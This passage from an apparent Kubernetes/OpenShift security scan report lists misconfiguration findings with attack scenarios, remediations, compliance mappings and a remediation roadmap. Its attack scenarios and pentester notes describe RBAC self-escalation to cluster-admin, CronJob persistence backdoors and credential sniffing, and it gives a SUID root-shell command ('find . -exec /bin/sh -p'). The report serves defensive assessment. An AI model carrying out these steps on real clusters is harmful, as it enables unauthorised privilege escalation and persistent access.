4. Attacker uses the privileged pod to escape to the host

**Remediation:** Set the PSA enforce label to 'restricted' (strongest) or 'baseline' (minimum). Apply to the namespace metadata labels.

**Recommended Configuration:**

```yaml
apiVersion: v1
kind: Namespace
metadata:
  name: my-namespace
  labels:
    pod-security.kubernetes.io/enforce: restricted
    pod-security.kubernetes.io/warn: restricted
```

**Compliance:** CIS: 5.7.1 - Create administrative boundaries using namespaces | FedRAMP: CM-6 [Low, Moderate, High] | NIST 800-53: CM-6 - Configuration Settings

**Exploitability:** Low-Privilege User, Malicious Tenant | Prerequisite: none
**Pentester Note:** PSA in warn-only mode logs violations but doesn't block them. Deploy a privileged pod to test enforcement.

---

### Operator RBAC Manipulation

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-016
- **Description:** The operator's service account can create or modify RBAC resources (Roles, ClusterRoles, RoleBindings, ClusterRoleBindings). This allows the operator — or an attacker who compromises it — to grant itself additional permissions.

**Affected Resources (2):**

- `vuln-operator/vuln-operator`
- `vuln-operator/vuln-operator`

**Attack Scenario:**

1. Attacker compromises operator pod
2. Uses SA token to create a new ClusterRoleBinding granting cluster-admin to the compromised SA
3. Now has full cluster admin access
4. Creates backdoor SAs and bindings for persistent access

**Remediation:** Remove create/update/patch verbs on RBAC resources from the operator's role. If RBAC management is required, scope it to specific resource names rather than wildcards.

**Compliance:** CIS: 5.1.8 - Limit use of the Bind, Impersonate and Escalate permissions | FedRAMP: AC-2 [Low, Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod | Prerequisite: sa_token_theft
**Pentester Note:** Operator can modify its own RBAC. Escalate permissions beyond what was originally granted.

---

### Plaintext Internal Service

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-025
- **Description:** Internal service communicates over plaintext HTTP (port 80, 8080, etc.) without TLS encryption. Traffic can be intercepted by any pod with network access.

**Affected Resources (2):**

- `Cluster/`
- `Cluster/`

**Attack Scenario:**

1. Attacker gains shell in any pod in the same network segment
2. Sniffs traffic to the plaintext service using tcpdump or similar
3. Captures authentication tokens, session cookies, or API keys in transit
4. Replays captured credentials to impersonate legitimate clients

**Remediation:** Enable TLS for all internal services. Use a service mesh for automatic mTLS or configure TLS termination at the service level.

**Compliance:** FedRAMP: SC-8 [Moderate, High] | NIST 800-53: SC-8 - Transmission Confidentiality and Integrity

**Exploitability:** Compromised Pod, Malicious Tenant | Prerequisite: network_position
**Pentester Note:** Plaintext services expose data in transit. Check for credentials, tokens, or PII in the traffic.

---

### Wildcard RBAC Role

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-032
- **Description:** A ClusterRole or Role uses wildcard (*) for resources and/or verbs, granting access to all current and future API resources with all possible operations.

**Affected Resources (9):**

- `vuln-operator/vuln-operator-sa`
- `ClusterRole 'cluster-reader'/`
- `ClusterRole 'dedicated-admins-cluster'/`
- `ClusterRole 'dedicated-admins-project'/`
- `ClusterRole 'dedicated-readers'/`
- `ClusterRole 'cluster-reader'/`
- `ClusterRole 'dedicated-admins-cluster'/`
- `ClusterRole 'dedicated-admins-project'/`
- `ClusterRole 'dedicated-readers'/`

**Attack Scenario:**

1. Wildcard role grants access to resources that may be added in the future
2. Attacker compromises SA bound to this role
3. New CRDs or API resources are automatically accessible without RBAC update
4. Security reviews cannot enumerate the actual access surface of a wildcard role

**Remediation:** Replace wildcard permissions with explicit lists of resources and verbs. Audit which resources the service account actually uses (via audit logs) and restrict to those.

**Insecure Configuration:**

```yaml
rules:
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*"]
```

**Secure Configuration:**

```yaml
rules:
- apiGroups: [""]
  resources: ["pods", "services"]
  verbs: ["get", "list", "watch"]
```

**Compliance:** CIS: 5.1.3 - Minimize wildcard use in Roles and ClusterRoles | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: sa_token_theft
**Pentester Note:** Wildcard roles grant access to all resources in scope. Test for secret read, pod exec, and escalation.

---

### CronJob Persistence

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-064
- **Description:** Service account can create CronJobs, enabling scheduled persistence. An attacker can create a CronJob that runs periodically to maintain access, exfiltrate data, or re-establish backdoors.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-sa`

**Attack Scenario:**

1. Compromise SA with CronJob creation permissions
2. Create CronJob that runs every hour to check and re-create backdoor ClusterRoleBinding
3. Persistence survives manual cleanup — attacker access is restored on next CronJob execution

**Remediation:** Remove create verb on cronjobs and jobs from service account roles unless explicitly required for the operator's function.

**Compliance:** FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod | Prerequisite: sa_token_theft
**Pentester Note:** Create a CronJob that runs periodically to maintain access. Survives pod deletion.

---

### Tenant API Access

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-086
- **Description:** A simulated attacker tenant pod (using the namespace's default SA) can access API resources in the target namespace. This proves RBAC isolation failure from a real tenant perspective.

**Affected Resources (2):**

- `recon-tenant-10933/`
- `recon-tenant-10933/`

**Attack Scenario:**

1. Create or compromise a pod in a neighbor tenant namespace
2. Use the mounted SA token to query the Kubernetes API
3. Read secrets, list pods, or exec into containers in the target namespace
4. Full access to target tenant's workloads and data

**Remediation:** Ensure default SAs have no cross-namespace permissions. Use namespace-scoped Roles. Review ClusterRoleBindings for overly broad subjects.

**Compliance:** CIS: 5.1.5 - Ensure default SA is not actively used | FedRAMP: AC-4 [Moderate, High] | NIST 800-53: AC-4 - Information Flow Enforcement | PCI DSS: 7.1 - Restrict access by business need | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Malicious Tenant | Prerequisite: none
**Pentester Note:** Proven via active tenant test — the default SA in a neighbor namespace has cross-tenant API access.

---

### Webhook Cross-Tenant Scope

- **Severity:** IMPORTANT
- **Rule:** K8S-SEC-087
- **Description:** A mutating or validating webhook installed from a tenant namespace applies cluster-wide or to other tenant namespaces. The webhook owner can intercept or block pod creation across tenants.

**Affected Resources (2):**

- `Group 'system/`
- `Group 'system/`

**Attack Scenario:**

1. Tenant A installs a MutatingWebhookConfiguration with no namespaceSelector
2. Webhook intercepts pod creation in all namespaces including tenant B
3. Webhook modifies pod specs to inject sidecars, mount secrets, or change images
4. Tenant A gains control over tenant B's workloads

**Remediation:** Restrict webhook creation to platform team namespaces. Require namespaceSelector on all webhooks. Use admission policies to block tenant-scoped webhook creation.

**Compliance:** FedRAMP: SI-7 [Moderate, High] | NIST 800-53: SI-7 - Software Integrity | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Malicious Tenant | Prerequisite: none
**Pentester Note:** A MutatingWebhook from another tenant can modify your pods. Check what mutations it applies.

---

### No Resource Limits

- **Severity:** MODERATE
- **Rule:** K8S-SEC-008
- **Description:** Container has no CPU or memory limits set. A compromised or misbehaving container can consume all node resources, causing denial of service to other workloads.

**Affected Resources (9):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`
- `vuln-workloads/vuln-app (container: app)`
- `vuln-operator/vuln-operator`
- `vuln-operator/`
- `dedicated-admin/`
- `open-cluster-management-2q7t6bqgdtqc83l6k7n9ejhnhd6kd538/`
- `open-cluster-management-agent-addon/`
- `openshift/`
- `vuln-workloads/`

**Attack Scenario:**

1. Attacker gains shell in container without resource limits
2. Launches crypto-mining or fork bomb to consume all CPU/memory
3. Other pods on the node are starved and crash or become unresponsive
4. Node may become NotReady, triggering cascading failures

**Remediation:** Set both resource requests and limits for CPU and memory on all containers.

**Insecure Configuration:**

```yaml
containers:
- name: app
  image: myapp
```

**Secure Configuration:**

```yaml
containers:
- name: app
  image: myapp
  resources:
    requests:
      cpu: 100m
      memory: 128Mi
    limits:
      cpu: 500m
      memory: 512Mi
```

**Compliance:** CIS: 5.4.1 - Ensure resource requests and limits are set | FedRAMP: SC-5 [Low, Moderate, High] | NIST 800-53: SC-6 - Resource Availability

**Exploitability:** Compromised Pod, Malicious Tenant | Prerequisite: pod_compromise
**Pentester Note:** Resource exhaustion DoS — a pod without limits can starve co-located workloads. Lower priority unless targeting availability.

---

### Unrestricted Egress

- **Severity:** MODERATE
- **Rule:** K8S-SEC-027
- **Description:** Pods have unrestricted outbound internet access. A compromised pod can exfiltrate data, download additional tools, or communicate with command-and-control servers.

**Affected Resources (2):**

- `vuln-operator/recon-25087`
- `recon-tenant-10933/tenant-recon-41254`

**Attack Scenario:**

1. Attacker compromises pod
2. Downloads additional attack tools from the internet (nmap, metasploit)
3. Exfiltrates stolen secrets and data to attacker-controlled server
4. Establishes reverse shell or C2 channel for persistent access

**Remediation:** Implement egress NetworkPolicies. Allow only required outbound destinations (DNS, specific API endpoints). Block direct internet access for workloads that don't need it.

**Compliance:** FedRAMP: SC-7 [Low, Moderate, High] | NIST 800-53: SC-7 - Boundary Protection

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Unrestricted egress enables data exfiltration, C2 communication, and cloud metadata access.

---

### RBAC Escalation Permissions

- **Severity:** MODERATE
- **Rule:** K8S-SEC-033
- **Description:** Service account has bind, escalate, or impersonate verbs on RBAC resources. These verbs allow a subject to grant itself or others permissions beyond what it currently has — the RBAC equivalent of privilege escalation.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-sa`

**Attack Scenario:**

1. Attacker compromises SA with 'escalate' verb on ClusterRoles
2. Modifies an existing ClusterRole to add wildcard permissions
3. Or uses 'bind' to create a ClusterRoleBinding granting cluster-admin to any SA
4. Achieves full cluster admin access through RBAC self-escalation

**Remediation:** Remove bind, escalate, and impersonate verbs from service account roles unless absolutely required. These verbs should only be held by cluster administrators.

**Compliance:** CIS: 5.1.8 - Limit use of the Bind, Impersonate and Escalate permissions | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege

**Exploitability:** Compromised Pod, Low-Privilege User | Prerequisite: sa_token_theft
**Pentester Note:** Escalation verbs allow self-promotion to cluster-admin. Create a ClusterRoleBinding granting yourself full access.

---

### Missing ResourceQuota

- **Severity:** MODERATE
- **Rule:** K8S-SEC-088
- **Description:** Tenant namespace has no ResourceQuota configured. A tenant can consume unbounded cluster resources (CPU, memory, storage, pods), starving other tenants.

**Affected Resources (28):**

- `vuln-operator/`
- `dedicated-admin/`
- `open-cluster-management-2q7t6bqgdtqc83l6k7n9ejhnhd6kd538/`
- `open-cluster-management-agent-addon/`
- `openshift/`
- `vuln-workloads/`
- `openshift-cluster-machine-approver/`
- `openshift-config/`
- `openshift-config-managed/`
- `openshift-dns/`
- *... and 18 more*

**Attack Scenario:**

1. Malicious or misconfigured tenant creates many pods or large resource requests
2. Cluster resources are exhausted
3. Other tenants' pods cannot schedule or are evicted
4. Denial of service across the cluster

**Remediation:** Configure ResourceQuota for every tenant namespace with limits on pods, requests.cpu, requests.memory, limits.cpu, limits.memory, and persistentvolumeclaims.

**Compliance:** CIS: 5.4.1 - Ensure Resource Quotas are configured | FedRAMP: SC-5 [Low, Moderate, High] | NIST 800-53: SC-6 - Resource Availability | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Malicious Tenant | Prerequisite: none
**Pentester Note:** No ResourceQuota means a single tenant can exhaust CPU/memory/storage. Deploy resource-hungry pods to test.

---

### No Node Scheduling Isolation

- **Severity:** MODERATE
- **Rule:** K8S-SEC-090
- **Description:** Tenant pods have no nodeSelector, nodeAffinity, or taint tolerations to constrain scheduling. Tenants share nodes freely, increasing the blast radius of node-level attacks.

**Affected Resources (2):**

- `vuln-operator/`
- `vuln-workloads/`

**Attack Scenario:**

1. Tenant A's pod schedules on the same node as tenant B
2. Tenant A exploits container escape vulnerability
3. Attacker accesses host filesystem shared with tenant B's pods
4. Cross-tenant data access via shared node resources

**Remediation:** Use nodeSelector or nodeAffinity to pin tenants to dedicated node pools. Apply taints to node pools and matching tolerations to tenant workloads.

**Compliance:** FedRAMP: SC-39 [Moderate, High] | NIST 800-53: SC-39 - Process Isolation | PCI DSS: 1.2 - Network segmentation controls | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.6 - System Boundaries

**Exploitability:** Malicious Tenant | Prerequisite: none
**Pentester Note:** Shared nodes increase blast radius of container escape. If you escape, you can access other tenants' pods on the same node.

---

### Insecure Image Pull Policy

- **Severity:** LOW
- **Rule:** K8S-SEC-014
- **Description:** Container uses imagePullPolicy: Never or imagePullPolicy: IfNotPresent with a mutable tag. The cluster may run stale or tampered images that differ from the registry version.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2 (container: operator)`

**Attack Scenario:**

1. Attacker gains access to a node (e.g., via container escape on another pod)
2. Replaces the cached image on the node with a backdoored version
3. When the pod restarts, it uses the local tampered image (pullPolicy: Never/IfNotPresent)
4. Attacker gains code execution without modifying the registry

**Remediation:** Set imagePullPolicy: Always and pin images by digest. For air-gapped environments, use a trusted internal registry with image verification.

**Insecure Configuration:**

```yaml
imagePullPolicy: Never
```

**Secure Configuration:**

```yaml
imagePullPolicy: Always
image: myapp@sha256:abc123...
```

**Compliance:** CIS: 5.5.1 - Configure Image Provenance using ImagePolicyWebhook | FedRAMP: SI-7 [Moderate, High] | NIST 800-53: SI-7 - Software, Firmware, and Information Integrity

**Exploitability:** Insider/Elevated | Prerequisite: node_access
**Pentester Note:** Always pull policy disabled means cached images are used. If you can poison the node image cache, workloads pull your image.

---

### SUID Privilege Escalation

- **Severity:** INFO
- **Rule:** K8S-SEC-060
- **Description:** SUID/SGID binaries found inside a container that can be used for privilege escalation. Binaries like find, vim, python, bash, and env with the SUID bit allow a non-root user to execute commands as root.

**Affected Resources (1):**

- `vuln-operator/vuln-operator-5478d59848-j8lj2`

**Attack Scenario:**

1. Attacker gains shell as non-root user inside container
2. Discovers SUID binary (e.g., find with SUID bit)
3. Uses SUID binary to escalate to root: find . -exec /bin/sh -p \;
4. Root access enables container escape if combined with other misconfigurations

**Remediation:** Remove SUID bits from unnecessary binaries. Use minimal base images (distroless, scratch) that don't include shells or package managers.

**Compliance:** CIS: 5.2.9 - Minimize the admission of containers with SUID binaries | FedRAMP: AC-6 [Moderate, High] | NIST 800-53: AC-6 - Least Privilege | PCI DSS: 2.2.1 - Secure configuration standards | HIPAA: 164.312(a)(1) - Access Control | SOC 2: CC6.1 - Logical Access

**Exploitability:** Compromised Pod | Prerequisite: pod_compromise
**Pentester Note:** Check GTFOBins for exploitation of detected SUID binaries. Combine with allowPrivilegeEscalation (K8S-SEC-005).

## Remediation Roadmap

### Immediate (Critical Risk)

1. **Host Network Access** — Remove hostNetwork: true. Use Service type LoadBalancer or Ingress/Route for external access. If host port binding is ne [K8S-SEC-002] (1 resource(s))
2. **Host PID Namespace Access** — Remove hostPID: true. Use dedicated monitoring tools (Prometheus node-exporter with proper RBAC) instead of direct host  [K8S-SEC-003] (1 resource(s))
3. **Privileged Container** — Remove privileged: true from the container securityContext. Use specific Linux capabilities instead of full privileged a [K8S-SEC-001] (3 resource(s))
4. **Dangerous Effective Capabilities** — Drop all capabilities and add only those specifically required. Use securityContext.capabilities.drop: ['ALL'] and add b [K8S-SEC-061] (5 resource(s))
5. **Sensitive Host Path Mount** — Replace hostPath volumes with PersistentVolumes backed by a CSI driver. If host access is unavoidable, mount the minimum [K8S-SEC-006] (2 resource(s))
6. **Permissive Security Context Constraint** — Use the most restrictive SCC possible. For most workloads, 'restricted' or 'nonroot' SCC is sufficient. Create a custom  [K8S-SEC-012] (2 resource(s))
7. **Cluster-Admin Binding** — Remove the cluster-admin ClusterRoleBinding. Create a custom ClusterRole with only the specific permissions required. No [K8S-SEC-031] (8 resource(s))
8. **Impersonation Permission** — Remove impersonate verb from service account roles. If impersonation is required, restrict to specific users/groups via  [K8S-SEC-068] (1 resource(s))
9. **Namespace Run-Level Escalation** — Restrict namespace create and update permissions to cluster administrators only. Use admission webhooks (OPA/Gatekeeper) [K8S-SEC-100] (1 resource(s))
10. **Unclassified Finding** — Investigate the finding and apply appropriate remediation based on the specific issue described. [K8S-SEC-999] (103 resource(s))
11. **Service Account Secret Access** — Remove cluster-wide secret read permissions. If secret access is required, scope it to specific secret names using resou [K8S-SEC-030] (5 resource(s))
12. **Kernel Container Escape CVE** — Update the node's kernel to a version that patches the identified CVEs. On managed platforms (ROSA/ARO), ensure the clus [K8S-SEC-095] (3 resource(s))
13. **Dangerous File Capabilities** — Remove file capabilities from container images during the build process. Use 'setcap -r /path/to/binary' to strip capabi [K8S-SEC-101] (1 resource(s))
14. **Cross-Tenant Resource Access** — Restrict RBAC to namespace-scoped Roles instead of ClusterRoles. Remove ClusterRoleBindings that grant cross-namespace a [K8S-SEC-084] (75 resource(s))
15. **Secret Exposure in Logs** — Sanitize application logging to redact sensitive values. Use structured logging with explicit allow-lists for logged fie [K8S-SEC-010] (2 resource(s))

### Short-Term (High Risk)

1. **Running as Root** — Set runAsNonRoot: true and specify a non-root runAsUser (e.g., 10000). Ensure the container image is built to run as non [K8S-SEC-004] (1 resource(s))
2. **Privilege Escalation Allowed** — Set allowPrivilegeEscalation: false explicitly in the container securityContext. [K8S-SEC-005] (1 resource(s))
3. **Latest or Untagged Image** — Pin all images by immutable SHA256 digest. Use an admission controller to enforce digest pinning. [K8S-SEC-007] (4 resource(s))
4. **Secret in Environment Variable** — Store secrets in Kubernetes Secret objects and mount them as files, not environment variables. Rotate any secrets that w [K8S-SEC-009] (4 resource(s))
5. **Wildcard RBAC Role** — Replace wildcard permissions with explicit lists of resources and verbs. Audit which resources the service account actua [K8S-SEC-032] (9 resource(s))
6. **Webhook Cross-Tenant Scope** — Restrict webhook creation to platform team namespaces. Require namespaceSelector on all webhooks. Use admission policies [K8S-SEC-087] (2 resource(s))
7. **CronJob Persistence** — Remove create verb on cronjobs and jobs from service account roles unless explicitly required for the operator's functio [K8S-SEC-064] (1 resource(s))
8. **Plaintext Internal Service** — Enable TLS for all internal services. Use a service mesh for automatic mTLS or configure TLS termination at the service  [K8S-SEC-025] (2 resource(s))
9. **Weak Pod Security Admission** — Set the PSA enforce label to 'restricted' (strongest) or 'baseline' (minimum). Apply to the namespace metadata labels. [K8S-SEC-013] (2 resource(s))
10. **Missing Network Policy** — Create a default-deny NetworkPolicy, then add explicit allow rules for required traffic flows. [K8S-SEC-011] (8 resource(s))
11. **Tenant API Access** — Ensure default SAs have no cross-namespace permissions. Use namespace-scoped Roles. Review ClusterRoleBindings for overl [K8S-SEC-086] (2 resource(s))
12. **Operator RBAC Manipulation** — Remove create/update/patch verbs on RBAC resources from the operator's role. If RBAC management is required, scope it to [K8S-SEC-016] (2 resource(s))

### Medium-Term (Hardening)

1. **No Resource Limits** — Set both resource requests and limits for CPU and memory on all containers. [K8S-SEC-008] (9 resource(s))
2. **RBAC Escalation Permissions** — Remove bind, escalate, and impersonate verbs from service account roles unless absolutely required. These verbs should o [K8S-SEC-033] (1 resource(s))
3. **Unrestricted Egress** — Implement egress NetworkPolicies. Allow only required outbound destinations (DNS, specific API endpoints). Block direct  [K8S-SEC-027] (2 resource(s))
4. **Missing ResourceQuota** — Configure ResourceQuota for every tenant namespace with limits on pods, requests.cpu, requests.memory, limits.cpu, limit [K8S-SEC-088] (28 resource(s))
5. **No Node Scheduling Isolation** — Use nodeSelector or nodeAffinity to pin tenants to dedicated node pools. Apply taints to node pools and matching tolerat [K8S-SEC-090] (2 resource(s))
6. **Insecure Image Pull Policy** — Set imagePullPolicy: Always and pin images by digest. For air-gapped environments, use a trusted internal registry with  [K8S-SEC-014] (1 resource(s))

## Compliance Mapping

### CIS Kubernetes Benchmark

| Control | Findings | Severity |
|---------|----------|----------|
| 5.1.1 - Ensure RBAC is in use | K8S-SEC-100, K8S-SEC-084 | CRITICAL |
| 5.1.1 - Ensure that the cluster-admin role is only used where required | K8S-SEC-031, K8S-SEC-030 | CRITICAL |
| 5.1.2 - Minimize access to secrets | K8S-SEC-010 | CRITICAL |
| 5.1.3 - Minimize wildcard use in Roles and ClusterRoles | K8S-SEC-032 | IMPORTANT |
| 5.1.5 - Ensure default SA is not actively used | K8S-SEC-086 | IMPORTANT |
| 5.1.8 - Limit use of the Bind, Impersonate and Escalate permissions | K8S-SEC-068, K8S-SEC-016, K8S-SEC-033 | CRITICAL |
| 5.2.1 - Minimize the admission of privileged containers | K8S-SEC-001 | CRITICAL |
| 5.2.13 - Minimize the admission of containers with added capabilities | K8S-SEC-101 | CRITICAL |
| 5.2.13 - Minimize the admission of containers with host path volumes | K8S-SEC-006 | CRITICAL |
| 5.2.2 - Minimize the admission of containers with hostPID | K8S-SEC-003 | CRITICAL |
| 5.2.4 - Minimize the admission of containers with hostNetwork | K8S-SEC-002 | CRITICAL |
| 5.2.5 - Minimize the admission of containers with allowPrivilegeEscalation | K8S-SEC-005 | IMPORTANT |
| 5.2.6 - Minimize the admission of root containers | K8S-SEC-004 | IMPORTANT |
| 5.2.8 - Minimize the admission of containers with added capabilities | K8S-SEC-061 | CRITICAL |
| 5.2.9 - Minimize the admission of containers with SUID binaries | K8S-SEC-060 | INFO |
| 5.3.2 - Ensure NetworkPolicy is configured for all namespaces | K8S-SEC-011 | IMPORTANT |
| 5.4.1 - Ensure Resource Quotas are configured | K8S-SEC-088 | MODERATE |
| 5.4.1 - Ensure resource requests and limits are set | K8S-SEC-008 | MODERATE |
| 5.4.1 - Prefer using secrets as files over environment variables | K8S-SEC-009 | IMPORTANT |
| 5.5.1 - Configure Image Provenance using ImagePolicyWebhook | K8S-SEC-007, K8S-SEC-014 | IMPORTANT |
| 5.7.1 - Create administrative boundaries | K8S-SEC-086 | IMPORTANT |
| 5.7.1 - Create administrative boundaries using namespaces | K8S-SEC-084, K8S-SEC-013 | CRITICAL |

### NIST 800-53

| Control | Findings | Severity |
|---------|----------|----------|
| AC-2 - Account Management | K8S-SEC-031, K8S-SEC-016 | CRITICAL |
| AC-2(7) - Privileged User Accounts | K8S-SEC-031 | CRITICAL |
| AC-3 - Access Enforcement | K8S-SEC-003, K8S-SEC-006, K8S-SEC-068, K8S-SEC-032, K8S-SEC-087, K8S-SEC-013, K8S-SEC-016, K8S-SEC-033 | CRITICAL |
| AC-4 - Information Flow Enforcement | K8S-SEC-002, K8S-SEC-084, K8S-SEC-011, K8S-SEC-086, K8S-SEC-027, K8S-SEC-090 | CRITICAL |
| AC-6 - Least Privilege | K8S-SEC-003, K8S-SEC-061, K8S-SEC-012, K8S-SEC-031, K8S-SEC-068, K8S-SEC-100, K8S-SEC-030, K8S-SEC-101, K8S-SEC-084, K8S-SEC-004, K8S-SEC-005, K8S-SEC-032, K8S-SEC-064, K8S-SEC-086, K8S-SEC-016, K8S-SEC-033, K8S-SEC-060 | CRITICAL |
| AC-6(10) - Least Privilege: Prohibit Non-Privileged Users from Executing Privileged Functions | K8S-SEC-001, K8S-SEC-005 | CRITICAL |
| AC-6(10) - Prohibit Non-Privileged Users from Executing Privileged Functions | K8S-SEC-030 | CRITICAL |
| AC-6(2) - Non-Privileged Access for Nonsecurity Functions | K8S-SEC-004, K8S-SEC-033 | IMPORTANT |
| AC-6(9) - Least Privilege: Log Use of Privileged Functions | K8S-SEC-001, K8S-SEC-012 | CRITICAL |
| AC-6(9) - Log Use of Privileged Functions | K8S-SEC-100 | CRITICAL |
| AU-12 - Audit Record Generation | K8S-SEC-010 | CRITICAL |
| AU-3 - Content of Audit Records | K8S-SEC-010 | CRITICAL |
| CM-2 - Baseline Configuration | K8S-SEC-007 | IMPORTANT |
| CM-3 - Configuration Change Control | K8S-SEC-014 | LOW |
| CM-5 - Access Restrictions for Change | K8S-SEC-087 | IMPORTANT |
| CM-6 - Configuration Settings | K8S-SEC-013 | IMPORTANT |
| CM-6(1) - Automated Management, Application, and Verification | K8S-SEC-013 | IMPORTANT |
| CM-7 - Least Functionality | K8S-SEC-012, K8S-SEC-101, K8S-SEC-032, K8S-SEC-060 | CRITICAL |
| CM-7(1) - Least Functionality: Periodic Review | K8S-SEC-001, K8S-SEC-004 | CRITICAL |
| CP-2 - Contingency Plan | K8S-SEC-008 | MODERATE |
| IA-5 - Authenticator Management | K8S-SEC-009 | IMPORTANT |
| IA-5(7) - No Embedded Unencrypted Static Authenticators | K8S-SEC-009 | IMPORTANT |
| RA-5 - Vulnerability Monitoring and Scanning | K8S-SEC-095 | CRITICAL |
| SA-12 - Supply Chain Protection | K8S-SEC-007 | IMPORTANT |
| SC-28 - Protection of Information at Rest | K8S-SEC-006, K8S-SEC-009 | CRITICAL |
| SC-28(1) - Cryptographic Protection | K8S-SEC-009 | IMPORTANT |
| SC-39 - Process Isolation | K8S-SEC-003, K8S-SEC-061, K8S-SEC-090 | CRITICAL |
| SC-4 - Information in Shared System Resources | K8S-SEC-006, K8S-SEC-084 | CRITICAL |
| SC-5 - Denial-of-Service Protection | K8S-SEC-008, K8S-SEC-088 | MODERATE |
| SC-6 - Resource Availability | K8S-SEC-008, K8S-SEC-088 | MODERATE |
| SC-7 - Boundary Protection | K8S-SEC-002, K8S-SEC-011, K8S-SEC-027 | CRITICAL |
| SC-7(5) - Deny by Default / Allow by Exception | K8S-SEC-002, K8S-SEC-011, K8S-SEC-027 | CRITICAL |
| SC-8 - Transmission Confidentiality and Integrity | K8S-SEC-025 | IMPORTANT |
| SC-8(1) - Cryptographic Protection | K8S-SEC-025 | IMPORTANT |
| SI-11 - Error Handling | K8S-SEC-010 | CRITICAL |
| SI-2 - Flaw Remediation | K8S-SEC-095 | CRITICAL |
| SI-4 - System Monitoring | K8S-SEC-010 | CRITICAL |
| SI-7 - Software Integrity | K8S-SEC-087 | IMPORTANT |
| SI-7 - Software, Firmware, and Information Integrity | K8S-SEC-007, K8S-SEC-064, K8S-SEC-014 | IMPORTANT |
| SI-7(1) - Integrity Checks | K8S-SEC-007, K8S-SEC-014 | IMPORTANT |

### FedRAMP

| Control | Findings | Severity |
|---------|----------|----------|
| AC-2 [Low, Moderate, High] | K8S-SEC-031, K8S-SEC-016 | CRITICAL |
| AC-3 [Low, Moderate, High] | K8S-SEC-003, K8S-SEC-006, K8S-SEC-068, K8S-SEC-013 | CRITICAL |
| AC-4 [Moderate, High] | K8S-SEC-002, K8S-SEC-084, K8S-SEC-011, K8S-SEC-086, K8S-SEC-027 | CRITICAL |
| AC-6 [Moderate, High] | K8S-SEC-003, K8S-SEC-061, K8S-SEC-012, K8S-SEC-031, K8S-SEC-068, K8S-SEC-100, K8S-SEC-030, K8S-SEC-101, K8S-SEC-084, K8S-SEC-004, K8S-SEC-005, K8S-SEC-032, K8S-SEC-064, K8S-SEC-086, K8S-SEC-016, K8S-SEC-033, K8S-SEC-060 | CRITICAL |
| AC-6(10) [Moderate, High] | K8S-SEC-001, K8S-SEC-030, K8S-SEC-005 | CRITICAL |
| AC-6(2) [Moderate, High] | K8S-SEC-004, K8S-SEC-033 | IMPORTANT |
| AC-6(9) [Moderate, High] | K8S-SEC-001, K8S-SEC-100 | CRITICAL |
| AU-12 [Low, Moderate, High] | K8S-SEC-010 | CRITICAL |
| AU-3 [Low, Moderate, High] | K8S-SEC-010 | CRITICAL |
| CM-2 [Low, Moderate, High] | K8S-SEC-007 | IMPORTANT |
| CM-3 [Moderate, High] | K8S-SEC-014 | LOW |
| CM-5 [Moderate, High] | K8S-SEC-087 | IMPORTANT |
| CM-6 [Low, Moderate, High] | K8S-SEC-013 | IMPORTANT |
| CM-7 [Low, Moderate, High] | K8S-SEC-012, K8S-SEC-032 | CRITICAL |
| CM-7 [Moderate, High] | K8S-SEC-101, K8S-SEC-060 | CRITICAL |
| CM-7(1) [Moderate, High] | K8S-SEC-001 | CRITICAL |
| IA-5 [Low, Moderate, High] | K8S-SEC-009 | IMPORTANT |
| IA-5(7) [Moderate, High] | K8S-SEC-009 | IMPORTANT |
| RA-5 [Low, Moderate, High] | K8S-SEC-095 | CRITICAL |
| SC-28 [Moderate, High] | K8S-SEC-006, K8S-SEC-009 | CRITICAL |
| SC-39 [Moderate, High] | K8S-SEC-061, K8S-SEC-090 | CRITICAL |
| SC-4 [Moderate, High] | K8S-SEC-006 | CRITICAL |
| SC-5 [Low, Moderate, High] | K8S-SEC-008, K8S-SEC-088 | MODERATE |
| SC-6 [High] | K8S-SEC-008, K8S-SEC-088 | MODERATE |
| SC-7 [Low, Moderate, High] | K8S-SEC-002, K8S-SEC-011, K8S-SEC-027 | CRITICAL |
| SC-7(5) [Moderate, High] | K8S-SEC-011 | IMPORTANT |
| SC-8 [Moderate, High] | K8S-SEC-025 | IMPORTANT |
| SI-2 [Low, Moderate, High] | K8S-SEC-095 | CRITICAL |
| SI-4 [Low, Moderate, High] | K8S-SEC-010 | CRITICAL |
| SI-7 [Moderate, High] | K8S-SEC-007, K8S-SEC-087, K8S-SEC-064, K8S-SEC-014 | IMPORTANT |
| SI-7(1) [Moderate, High] | K8S-SEC-007, K8S-SEC-014 | IMPORTANT |

### NSA/CISA

| Control | Findings | Severity |
|---------|----------|----------|
| Section 2 - RBAC: Avoid cluster-admin bindings | K8S-SEC-031 | CRITICAL |
| Section 2 - RBAC: Avoid wildcard permissions in roles | K8S-SEC-032 | IMPORTANT |
| Section 2 - RBAC: Default SA isolation | K8S-SEC-086 | IMPORTANT |
| Section 2 - RBAC: Prevent RBAC privilege escalation | K8S-SEC-016, K8S-SEC-033 | IMPORTANT |
| Section 2 - RBAC: Restrict cross-tenant access | K8S-SEC-084 | CRITICAL |
| Section 2 - RBAC: Restrict namespace creation to administrators | K8S-SEC-100 | CRITICAL |
| Section 2 - RBAC: Restrict service account permissions | K8S-SEC-030 | CRITICAL |
